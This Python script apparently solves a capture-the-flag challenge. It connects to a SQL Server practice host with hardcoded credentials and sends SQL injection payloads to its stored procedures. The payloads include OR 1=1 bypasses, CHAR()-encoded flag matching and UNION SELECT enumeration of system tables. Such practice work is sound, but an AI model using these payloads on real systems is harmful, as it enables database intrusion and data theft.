#!/usr/bin/env python3
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10360
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"


def call(cur, proc, username, password):
    try:
        cur.execute(f"EXEC [dbo].[{proc}] @username=%s, @password=%s", (username, password))
        out = []
        while True:
            if cur.description:
                out += [tuple(r) for r in cur.fetchall()]
            if not cur.nextset():
                break
        return out
    except Exception as e:
        return [("ERROR", str(e), "")]


def q(cur, sql):
    print(f"\n--- {sql}")
    try:
        cur.execute(sql)
        if cur.description:
            for r in cur.fetchall():
                print("ROW:", tuple(r))
    except Exception as e:
        print("ERROR:", repr(e))


def main():
    conn = pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=8, timeout=20)
    cur = conn.cursor()
    for sql in [
        "SELECT @@VERSION",
        "SELECT OBJECT_DEFINITION(OBJECT_ID('dbo.UnionSQLi'))",
        "SELECT OBJECT_DEFINITION(OBJECT_ID('dbo.BooleanSQLi'))",
        "SELECT OBJECT_DEFINITION(OBJECT_ID('dbo.ErrorSQLi'))",
        "SELECT name, COL_LENGTH('dbo.Accounts', name) FROM sys.columns WHERE object_id=OBJECT_ID('dbo.Accounts')",
        "SELECT HAS_PERMS_BY_NAME('dbo.Accounts','OBJECT','SELECT')",
    ]:
        q(cur, sql)

    tests = [
        ("UnionSQLi", "pleb_username", "x"),
        ("UnionSQLi", "pleb_username", "' OR 1=1--"),
        ("UnionSQLi", "' OR t1.password LIKE 'FLAG-%'--", "x"),
        ("UnionSQLi", "' OR t1.password LIKE CHAR(70)+CHAR(76)+CHAR(65)+CHAR(71)+CHAR(45)+CHAR(37)--", "x"),
        ("UnionSQLi", "' UNION SELECT 0,COLLATEPROPERTY(name,'CodePage'),name COLLATE SQL_Latin1_General_CP1_CI_AS FROM sys.objects--", "x"),
        ("UnionSQLi", "' UNION SELECT 0,OBJECT_NAME(object_id) COLLATE SQL_Latin1_General_CP1_CI_AS,name COLLATE SQL_Latin1_General_CP1_CI_AS FROM sys.columns--", "x"),
        ("BooleanSQLi", "pleb_username", "x"),
        ("BooleanSQLi", "' OR 1=1--", "x"),
        ("ErrorSQLi", "pleb_username", "x"),
        ("ErrorSQLi", "' OR 1=1--", "x"),
    ]
    for proc, u, p in tests:
        print(f"\n=== {proc} u={u!r} p={p!r} ===")
        for row in call(cur, proc, u, p):
            print("ROW:", row)


if __name__ == "__main__":
    main()
